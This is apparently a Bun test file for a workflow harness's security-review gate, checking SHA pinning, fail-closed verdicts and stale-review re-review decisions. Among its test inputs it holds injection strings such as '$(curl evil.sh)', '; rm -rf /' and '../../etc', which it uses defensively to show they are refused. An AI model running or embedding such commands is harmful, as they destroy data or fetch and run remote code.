import { describe, expect, test } from "bun:test";
import { readFileSync } from "fs";
import { join } from "path";

import type { ReReviewDecision } from "../lib/security-verdict";
import {
  RE_REVIEW,
  REVIEW_CURRENT,
  SECURITY_REREVIEW_EXHAUSTED,
  reReviewDecision,
  reviewIsCurrent,
  rookGateVerdict,
  rookReviewSha,
  rookScopeCommand,
} from "../lib/security-verdict";

/**
 * #129 — the security review can now fail a run.
 *
 * Measured twice in production before this existed: rook returned
 * `{"result":"FAIL"}` with a reproduced HIGH guard bypass, and the run
 * returned SHIPPED and opened a PR. The verdict was computed, logged, graded —
 * and read by nothing that could stop anything.
 *
 * What remains here drives lib/security-verdict.ts directly: the scope
 * command, the scope verdict, review currency (#169) and the re-review
 * decision (#171).
 */

const REPO_ROOT = join(import.meta.dir, "..");

const SHA = "3192a75c4f1e2b8d9a0c5e6f7081a2b3c4d5e6f7";
/** A different real commit — the #164 branch tip. */
const OTHER_SHA = "ef998b73c4f1e2b8d9a0c5e6f7081a2b3c4d5e6f";
const GOOD_SCOPE = { exitCode: 0, files: ["scripts/rook-review-scope.ts", "lib/security-verdict.ts"] };

// ── AC-2 ────────────────────────────────────────────────────────────────

describe("AC-2: the review scope is the commit SHA", () => {
  test("the scope command pins git to the workflow-supplied SHA", () => {
    const cmd = rookScopeCommand("/p", "/h", SHA, "/w/scope.json");
    expect(cmd).toContain(`--sha ${SHA}`);
    expect(cmd).toContain("/h/scripts/rook-review-scope.ts");
    expect(cmd).toContain(`--out '/w/scope.json'`);
    // A path with a space is the case unquoted interpolation breaks on first,
    // and it needs no attacker — PROJECT_ROOT is wherever the repo is checked
    // out.
    const spaced = rookScopeCommand("/My Projects/p", "/h", SHA, "/w/s.json");
    expect(spaced).toContain(`--project '/My Projects/p'`);
    expect(spaced).toContain(`--cwd '/My Projects/p'`);
  });

  test("rookReviewSha accepts a SHA and refuses anything else", () => {
    expect(rookReviewSha("3192a75")).toBe("3192a75");
    expect(rookReviewSha("3192A75")).toBe("3192a75");
    expect(rookReviewSha(" 3192a75 ")).toBe("3192a75");
    for (const bad of ["HEAD", "main", "abc", "", null, undefined, 42, {}, "3192a75; rm -rf /"]) {
      expect(rookReviewSha(bad), `${JSON.stringify(bad)} was accepted as a review SHA`).toBeNull();
    }
  });

  test("the scope command refuses to be built from a non-SHA", () => {
    for (const bad of ["HEAD", "main; rm -rf /", "", "$(curl evil.sh)"]) {
      expect(() => rookScopeCommand("/p", "/h", bad, "/w/s.json")).toThrow(/not a commit SHA/i);
    }
  });
});

// ── AC-3 / AC-6 ─────────────────────────────────────────────────────────

describe("AC-3: an empty scope blocks the run", () => {
  test("empty scope blocks even when rook returns PASS", () => {
    const v = rookGateVerdict({ exitCode: 0, files: [] }, { result: "PASS" });
    expect(v.verdict, "rook reviewed nothing and the run was allowed to proceed").toBe("FAIL");
    expect(v.failures.join(" ")).toMatch(/empty/i);
  });

  test("a non-empty scope with a rook PASS is the only way through", () => {
    expect(rookGateVerdict(GOOD_SCOPE, { result: "PASS" })).toEqual({
      spawned: true,
      verdict: "PASS",
      failures: [],
    });
  });

  test("the scope script itself refuses an empty diff", () => {
    // The other half: the verdict check above is only meaningful if the
    // script can actually produce exitCode != 0. Covered end-to-end against a
    // real git repository in test/rook-review-scope.test.ts.
    const scopeSource = readFileSync(join(REPO_ROOT, "scripts", "rook-review-scope.ts"), "utf-8");
    expect(scopeSource).toContain("REFUSE_EXIT");
  });
});

describe("AC-6: the scope determination fails closed", () => {
  const MALFORMED: Array<[string, unknown]> = [
    ["nothing at all", undefined],
    ["null", null],
    ["a string instead of a report", "ok"],
    ["a report with no exitCode", { files: ["a.ts"] }],
    ["a non-zero exitCode", { exitCode: 1, files: ["a.ts"] }],
    ["exitCode as a string", { exitCode: "0", files: ["a.ts"] }],
    ["files missing", { exitCode: 0 }],
    ["files null", { exitCode: 0, files: null }],
    ["files as a string", { exitCode: 0, files: "a.ts" }],
    ["files as an object", { exitCode: 0, files: { 0: "a.ts" } }],
    ["files empty", { exitCode: 0, files: [] }],
    // A list whose entries are not usable paths is the same absence of a
    // reviewed scope as an empty list, and `files.length` cannot tell them
    // apart. Found by security review of this change: the earlier draft
    // filtered to non-blank strings before counting and this one dropped it,
    // which is a fail-open inside a function whose contract is to fail closed
    // everywhere.
    ["files containing only an empty string", { exitCode: 0, files: [""] }],
    ["files containing only whitespace", { exitCode: 0, files: ["   ", "\t"] }],
    ["files containing nulls", { exitCode: 0, files: [null, null] }],
    ["files containing numbers", { exitCode: 0, files: [1, 2] }],
    ["files containing nested arrays", { exitCode: 0, files: [["a.ts"]] }],
  ];

  for (const [label, scope] of MALFORMED) {
    test(`fails closed on a malformed scope report — ${label}`, () => {
      const v = rookGateVerdict(scope, { result: "PASS" });
      expect(
        v.verdict,
        `${label} was treated as a successful non-empty scope`,
      ).toBe("FAIL");
      expect(v.failures.length).toBeGreaterThan(0);
    });
  }

  test("a usable path beside an unusable one is still a scope", () => {
    // The positive control for the filter above. A stricter rule — "every
    // entry must be a non-blank string" — would reject this, and then the
    // whole matrix would pass for a reason that has nothing to do with
    // emptiness. git produces clean paths; the filter exists to stop a
    // report of nothing from counting as a report of something.
    const v = rookGateVerdict({ exitCode: 0, files: ["", "lib/a.ts"] }, { result: "PASS" });
    expect(v.verdict).toBe("PASS");
  });

  test("a missing rook result is a FAIL, not a skip", () => {
    for (const rook of [undefined, null, {}, { result: "MAYBE" }, { result: "SKIP" }]) {
      const v = rookGateVerdict(GOOD_SCOPE, rook);
      expect(v.verdict, `rook returning ${JSON.stringify(rook)} was treated as a pass`).toBe("FAIL");
    }
  });

  test("a rook FAIL with no detail still names something actionable", () => {
    // gates/SCHEMA-GUIDE.md: a FAIL verdict must carry a non-empty failures
    // list. A FAIL nobody can act on blocks the run without saying what to fix.
    for (const rook of [
      { result: "FAIL" },
      { result: "FAIL", failures: [] },
      { result: "FAIL", failures: null },
      { result: "FAIL", failures: "injection in lib/a.ts" },
    ]) {
      const v = rookGateVerdict(GOOD_SCOPE, rook);
      expect(v.verdict).toBe("FAIL");
      expect(v.failures.length, JSON.stringify(rook)).toBeGreaterThan(0);
      for (const f of v.failures) expect(typeof f).toBe("string");
    }
  });

  test("rook's own failure strings are carried through", () => {
    const v = rookGateVerdict(GOOD_SCOPE, {
      result: "FAIL",
      failures: ["secret logged at gates/run-gate.ts:120", "unvalidated path join"],
    });
    expect(v.failures).toEqual([
      "secret logged at gates/run-gate.ts:120",
      "unvalidated path join",
    ]);
  });

  test("spawned reflects whether rook actually returned anything", () => {
    expect(rookGateVerdict(GOOD_SCOPE, null).spawned).toBe(false);
    expect(rookGateVerdict(GOOD_SCOPE, { result: "PASS" }).spawned).toBe(true);
  });
});

// ── AC-4 ────────────────────────────────────────────────────────────────

describe("AC-4: the verdict is recorded in workflow-state.json", () => {
  test("agents.rook.failures survives the schema", async () => {
    // Zod strips undeclared keys. Without `failures` on AgentSchema a rook FAIL
    // round-trips as a verdict with no reasons attached.
    const { WorkflowStateSchema } = await import("../gates/schema");
    const parsed = WorkflowStateSchema.partial().safeParse({
      agents: {
        rook: { spawned: true, verdict: "FAIL", failures: ["a", "b"] },
      },
    });
    expect(parsed.success, JSON.stringify((parsed as { error?: unknown }).error)).toBe(true);
    expect(
      (parsed as { data: { agents: { rook: { failures?: string[] } } } }).data.agents.rook.failures,
    ).toEqual(["a", "b"]);
  });

  test("agents.rook.failures rejects a bare string", async () => {
    const { WorkflowStateSchema } = await import("../gates/schema");
    const parsed = WorkflowStateSchema.partial().safeParse({
      agents: { rook: { spawned: true, verdict: "FAIL", failures: "one long prose blob" } },
    });
    expect(parsed.success).toBe(false);
  });
});

// ── AC-5 ────────────────────────────────────────────────────────────────

describe("AC-5: the standard no longer makes security conditional on size", () => {
  const spec = readFileSync(join(REPO_ROOT, "specs", "HARNESS-STANDARD.md"), "utf-8");

  for (const [label, pattern] of [
    ["the §5 process list", /If M\+ size .*Rook/],
    ["the Quality bar line", /Rook PASS if M\+/],
    ["the VERIFICATION mermaid node", /Rook security \(if M\+\)/],
    ["the phase table", /Quinn\/Rook conditional/],
  ] as Array<[string, RegExp]>) {
    test(`${label} no longer gates the security review on size`, () => {
      expect(spec.match(new RegExp(pattern, "g")) || []).toEqual([]);
    });
  }

  test("the standard still mentions the security review at all", () => {
    // The over-fix guard: deleting every mention of Rook would satisfy the four
    // assertions above while removing the requirement entirely.
    expect(spec).toMatch(/Rook/);
    expect(spec).toMatch(/every (build )?cycle|always/i);
  });
});

// ── #169 ────────────────────────────────────────────────────────────────

/**
 * The #169 currency matrix, driven over the library.
 *
 * `current` is the expected answer, and the positive rows matter as much as
 * the negative ones: a `reviewIsCurrent` that returned `false` unconditionally
 * would satisfy every refusal case.
 */
const CURRENCY_MATRIX: Array<[string, unknown, unknown, boolean]> = [
  ["the same full SHA", SHA, SHA, true],
  ["head abbreviates tested", SHA, SHA.slice(0, 8), true],
  ["tested abbreviates head", SHA.slice(0, 8), SHA, true],
  ["the same SHA in different case", SHA.toUpperCase(), SHA, true],
  ["the same SHA with whitespace", ` ${SHA} `, SHA, true],
  // The #164 run, exactly: a real review, pinned to a commit the remediation
  // round replaced. 236 insertions and 254 deletions across all four reviewed
  // files, and nothing compared the two values.
  ["the #164 mismatch", "3fe336f1", OTHER_SHA, false],
  ["two different full SHAs", SHA, OTHER_SHA, false],
  ["a short prefix that is not shared", SHA.slice(0, 7), OTHER_SHA.slice(0, 7), false],
  ["tested missing", undefined, SHA, false],
  ["tested null", null, SHA, false],
  ["tested is a ref name", "HEAD", SHA, false],
  ["tested is empty", "", SHA, false],
  ["tested is a number", 42, SHA, false],
  ["tested is an object", {}, SHA, false],
  ["tested carries a command", "3192a75; rm -rf /", SHA, false],
  ["head missing", SHA, undefined, false],
  ["head null", SHA, null, false],
  ["head is a ref name", SHA, "HEAD", false],
  ["head is empty", SHA, "", false],
  ["head is an array", SHA, [SHA], false],
  ["both missing", undefined, undefined, false],
  ["both malformed", "HEAD", "main", false],
];

describe("#169 stale commit: a review pinned to a superseded commit is not current", () => {
  for (const [label, tested, head, expected] of CURRENCY_MATRIX) {
    test(`${label} → ${expected ? "current" : "stale"}`, () => {
      const lib = reviewIsCurrent(tested, head);
      expect(lib.current, `${label}: the library read this as ${lib.current}`).toBe(expected);
      // A refusal that cannot say why is a refusal nobody can act on. And a
      // `reason` on a PASS would let a caller that checks truthiness of the
      // reason refuse a current review.
      if (expected) {
        expect(lib.reason, `${label}: a current review carried a reason`).toBeNull();
      } else {
        expect(typeof lib.reason, `${label}: a stale review carried no reason`).toBe("string");
        expect(lib.reason!.length).toBeGreaterThan(0);
      }
    });
  }

  test("the refusal names both commits, so it says what was reviewed and what shipped", () => {
    const r = reviewIsCurrent("3fe336f1", OTHER_SHA);
    expect(r.current).toBe(false);
    expect(r.reason).toContain("3fe336f1");
    expect(r.reason).toContain(OTHER_SHA.toLowerCase());
  });

  test("nothing here throws — a throw on this path is a refusal the caller can swallow", () => {
    for (const bad of [Symbol.iterator, () => {}, new Date(), NaN, Infinity]) {
      expect(() => reviewIsCurrent(bad as unknown, SHA)).not.toThrow();
      expect(() => reviewIsCurrent(SHA, bad as unknown)).not.toThrow();
    }
  });

  test("it is built on rookReviewSha rather than a second SHA rule", () => {
    // The brief's reason for putting this beside rookReviewSha: two different
    // notions of "is this a SHA" in one file is how the pair drifts. Anything
    // rookReviewSha refuses must be stale, in both positions.
    for (const bad of ["HEAD", "main", "abc", "", "3192a75; rm -rf /"]) {
      expect(rookReviewSha(bad)).toBeNull();
      expect(reviewIsCurrent(bad, SHA).current, `${bad} was accepted as a tested SHA`).toBe(false);
      expect(reviewIsCurrent(SHA, bad).current, `${bad} was accepted as a head SHA`).toBe(false);
    }
  });
});

// ── #171 the decision: re-review the new tip, or run out of attempts ────

/**
 * #171 — #169 stopped the run; this decides whether the stop is worth one more
 * review.
 *
 * Run `wf_6fbfa028-14e` on #239 spent 87.7 minutes and 1,287,510 subagent
 * tokens across 22 agents and merged nothing. Rook returned PASS with no
 * findings, and the run died at SHIP because the verify gate's self-heal loop
 * committed 00f21e21 — 7 files, 992 insertions — after the review had been
 * pinned to c5ebc2a4. The self-heal loop fires whenever the first verify
 * attempt leaves anything to fix, so the refusal had made the common path the
 * failing one.
 */
const STALE_CURRENCY = reviewIsCurrent(SHA, OTHER_SHA);
const CURRENT_CURRENCY = reviewIsCurrent(SHA, SHA);

const REREVIEW_MATRIX: Array<[string, unknown, unknown, unknown, ReReviewDecision]> = [
  ["a current review, nothing spent", CURRENT_CURRENCY, 0, 2, REVIEW_CURRENT],
  ["a current review with the cap already spent", CURRENT_CURRENCY, 2, 2, REVIEW_CURRENT],
  ["a stale review with the whole budget left", STALE_CURRENCY, 0, 2, RE_REVIEW],
  ["a stale review on the last round", STALE_CURRENCY, 1, 2, RE_REVIEW],
  ["a stale review with the cap spent", STALE_CURRENCY, 2, 2, SECURITY_REREVIEW_EXHAUSTED],
  ["a stale review past the cap", STALE_CURRENCY, 3, 2, SECURITY_REREVIEW_EXHAUSTED],
  ["a cap of zero", STALE_CURRENCY, 0, 0, SECURITY_REREVIEW_EXHAUSTED],
  // Fail-closed inputs. Every one of these is the absence of a reading that
  // says a round may be spent, and absence is not permission.
  ["no currency at all", undefined, 0, 2, SECURITY_REREVIEW_EXHAUSTED],
  ["a null currency", null, 0, 2, SECURITY_REREVIEW_EXHAUSTED],
  ["a currency that is a string", "CURRENT", 0, 2, SECURITY_REREVIEW_EXHAUSTED],
  ["a currency that is an array", [], 0, 2, SECURITY_REREVIEW_EXHAUSTED],
  ["a currency with no verdict", {}, 0, 2, SECURITY_REREVIEW_EXHAUSTED],
  ["a currency whose verdict is a string", { current: "yes" }, 0, 2, SECURITY_REREVIEW_EXHAUSTED],
  // The two self-contradictory shapes: "current, and here is why it is not",
  // and "stale, with no reason". Reading either as one of the two things it
  // says is picking at random.
  [
    "current with a reason attached",
    { current: true, reason: "the branch moved" },
    0,
    2,
    SECURITY_REREVIEW_EXHAUSTED,
  ],
  ["stale with no reason", { current: false }, 0, 2, SECURITY_REREVIEW_EXHAUSTED],
  ["stale with a blank reason", { current: false, reason: "   " }, 0, 2, SECURITY_REREVIEW_EXHAUSTED],
  ["an unreadable spent count", STALE_CURRENCY, undefined, 2, SECURITY_REREVIEW_EXHAUSTED],
  ["a fractional spent count", STALE_CURRENCY, 1.5, 2, SECURITY_REREVIEW_EXHAUSTED],
  ["a negative spent count", STALE_CURRENCY, -1, 2, SECURITY_REREVIEW_EXHAUSTED],
  ["NaN rounds", STALE_CURRENCY, NaN, 2, SECURITY_REREVIEW_EXHAUSTED],
  ["an infinite cap", STALE_CURRENCY, 0, Infinity, SECURITY_REREVIEW_EXHAUSTED],
  ["a cap that is a string", STALE_CURRENCY, 0, "2", SECURITY_REREVIEW_EXHAUSTED],
  ["an absent cap", STALE_CURRENCY, 0, undefined, SECURITY_REREVIEW_EXHAUSTED],
];

describe("#171 reReviewDecision: the stale review is re-run while a round remains", () => {
  for (const [label, currency, spent, cap, expected] of REREVIEW_MATRIX) {
    test(`${label} → ${expected}`, () => {
      const out = reReviewDecision(currency, spent, cap);
      expect(out.decision, `${label}: the library decided ${out.decision}`).toBe(expected);
      if (expected === REVIEW_CURRENT) {
        expect(out.reason, `${label}: a current review carried a reason`).toBeNull();
      } else {
        expect(typeof out.reason, `${label}: ${expected} carried no reason`).toBe("string");
        expect(out.reason!.trim().length).toBeGreaterThan(0);
      }
    });
  }

  test("the three verdicts are three different words", () => {
    // A decision whose members collapse is a decision the caller cannot act
    // on differently, which is the whole of AC-3: exhaustion must be readable
    // as neither of its neighbours.
    expect(new Set([REVIEW_CURRENT, RE_REVIEW, SECURITY_REREVIEW_EXHAUSTED]).size).toBe(3);
  });

  test("the re-review reason is the staleness reason, so it names both commits", () => {
    const out = reReviewDecision(STALE_CURRENCY, 0, 2);
    expect(out.reason).toBe(STALE_CURRENCY.reason);
    expect(out.reason).toContain(SHA);
    expect(out.reason).toContain(OTHER_SHA.toLowerCase());
  });

  test("the exhaustion reason says how many rounds were spent against what cap", () => {
    const out = reReviewDecision(STALE_CURRENCY, 2, 2);
    expect(out.decision).toBe(SECURITY_REREVIEW_EXHAUSTED);
    expect(out.reason).toContain("2");
    expect(out.reason, "the refusal does not say the attempts ran out").toMatch(
      /ran out of attempts/i,
    );
    // It still says WHY the review was not current, or the refusal names a
    // budget without naming the problem the budget was being spent on.
    expect(out.reason).toContain(OTHER_SHA.toLowerCase());
  });

  test("nothing throws — a throw here is a refusal the caller can swallow", () => {
    const hostile = new Proxy(
      {},
      {
        get() {
          throw new Error("hostile currency");
        },
      },
    );
    for (const bad of [hostile, Symbol.iterator, () => {}, new Date(), NaN]) {
      expect(() => reReviewDecision(bad as unknown, 0, 2)).not.toThrow();
      expect(() => reReviewDecision(STALE_CURRENCY, bad as unknown, bad as unknown)).not.toThrow();
    }
  });

  test("the exhaustion refusal is spelled once in the library", () => {
    // A second spelling is a second refusal path, reachable by code the first
    // one's tests never visit — which is how a refusal comes to exist that
    // nothing has ever proved can fire.
    const lib = readFileSync(join(REPO_ROOT, "lib", "security-verdict.ts"), "utf-8");
    const literals = lib.match(/"SECURITY_REREVIEW_EXHAUSTED"/g) || [];
    expect(literals.length, "the exhaustion name is written as a string literal more than once").toBe(1);
    expect((lib.match(/export const SECURITY_REREVIEW_EXHAUSTED/g) || []).length).toBe(1);
    expect((lib.match(/export function reReviewDecision/g) || []).length).toBe(1);
  });
});

describe("#171 the re-review's scope is the remediation diff", () => {
  test("the reviewed commit becomes --base and the new tip becomes --sha", () => {
    // AC-2. Without the base the second review re-reads the whole branch,
    // which is both slower and worse: the finding that matters is in the
    // commit the self-heal loop just wrote.
    const cmd = rookScopeCommand("/p", "/h", OTHER_SHA, "/w/scope-2.json", SHA);
    expect(cmd).toContain(`--sha ${OTHER_SHA.toLowerCase()}`);
    expect(cmd).toContain(`--base ${SHA}`);
  });

  test("no base at all leaves the script's origin/main default in place", () => {
    for (const none of [undefined, null, ""]) {
      const cmd = rookScopeCommand("/p", "/h", SHA, "/w/s.json", none as unknown as string);
      expect(cmd, `${JSON.stringify(none)} produced a --base flag`).not.toContain("--base");
    }
  });

  test("a base that is not a commit SHA is refused rather than quoted", () => {
    // Same argument as the --sha refusal: a value that needs quoting here is
    // not a commit, and three consecutive security reviews of this area each
    // found a hole in a filter that sanitised instead of refusing.
    for (const bad of ["HEAD", "origin/main", "main; rm -rf /", "$(curl evil.sh)", "../../etc"]) {
      expect(() =>
        rookScopeCommand("/p", "/h", SHA, "/w/s.json", bad),
      ).toThrow(/not a commit SHA/i);
    }
  });
});

// ── one definition per helper ───────────────────────────────────────────

describe("lib/security-verdict.ts defines each security helper exactly once", () => {
  // A second `export function rookReviewSha` would make which definition a
  // caller imports an ordering detail, and leave no single binding to mutate.
  const lib = readFileSync(join(REPO_ROOT, "lib", "security-verdict.ts"), "utf-8");

  test("the library still exports each of the four exactly once", () => {
    for (const name of ["rookReviewSha", "rookScopeCommand", "rookGateVerdict", "reviewIsCurrent"]) {
      expect(
        (lib.match(new RegExp(`export function ${name}\\b`, "g")) || []).length,
        `lib/security-verdict.ts does not export ${name} exactly once`,
      ).toBe(1);
    }
  });

  test("each new helper is exported once from the library", () => {
    for (const name of ["reReviewScope", "reReviewBaseFor", "resolveReReview", "securityRefusalName"]) {
      expect(
        (lib.match(new RegExp(`export function ${name}\\b`, "g")) ?? []).length,
        `${name} has more than one definition, so there is no single binding to mutate`,
      ).toBe(1);
    }
  });
});
